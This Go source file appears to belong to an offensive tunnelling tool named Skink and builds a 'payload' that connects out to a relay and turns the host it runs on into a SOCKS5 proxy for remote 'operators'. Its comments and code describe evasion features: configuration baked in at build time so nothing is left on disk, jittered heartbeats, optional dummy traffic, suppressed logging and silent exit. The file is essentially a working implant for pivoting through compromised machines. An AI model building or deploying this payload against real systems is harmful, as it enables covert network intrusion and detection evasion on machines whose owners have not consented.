// Payload: SOCKS5 proxy tunnel through Skink relay.
//
// Registers as a SOCKS5 tunnel on the relay. The relay exposes a public TCP
// port that operators can use as a SOCKS5 proxy. All SOCKS5 traffic is
// forwarded through the relay to this payload, which makes the actual
// outbound connections.
//
// Build with:
//
//	skink payload socks --relay relay.example.com:9090 --pass <relay-pass>
//
// Operator uses the relay address as SOCKS5 proxy:
//
//	curl --socks5 relay.example.com:10000 http://example.com
//
// Config is injected via ldflags, leaving no config files or env vars on disk.
package main

import (
	"os"
	"strconv"
	"time"

	"github.com/octagono/skink/src/tunnel"
	log "github.com/schollz/logger"
)

// Overridden by -ldflags -X at build time via skink payload command.
var (
	relayAddr    = "127.0.0.1:9090"
	relayPass    = ""
	subdomain    = ""
	password     = ""
	transport    = "tcp"
	heartbeatSec = "30"
	jitterStr    = "0.4"
	dummyTraffic = ""
	socks5Port   = "1080"
)

func main() {
	log.SetLevel("error")

	hbInterval, _ := strconv.Atoi(heartbeatSec)
	if hbInterval <= 0 {
		hbInterval = 30
	}
	jitter, _ := strconv.ParseFloat(jitterStr, 64)
	if jitter < 0 || jitter > 1 {
		jitter = 0.4
	}
	s5port, _ := strconv.Atoi(socks5Port)
	if s5port <= 0 {
		s5port = 1080
	}

	cfg := tunnel.Config{
		ServerAddr: relayAddr,
		ServerPass: relayPass,
		Subdomain:  subdomain,
		Password:   password,
		TunnelType: tunnel.TunnelTypeSOCKS5,
		Transport:  transport,
		SOCKS5Port: s5port,
		Heartbeat: tunnel.HeartbeatConfig{
			Interval: time.Duration(hbInterval) * time.Second,
			Jitter:   jitter,
		},
	}
	if dummyTraffic != "" {
		if dur, err := time.ParseDuration(dummyTraffic); err == nil {
			cfg.DummyTrafficInterval = dur
		}
	}

	// No local listener needed — the relay creates a TCP proxy that
	// forwards SOCKS5 connections through the tunnel to this client.
	client := tunnel.NewClient(cfg)
	if err := client.Start(); err != nil {
		os.Exit(1)
	}
}
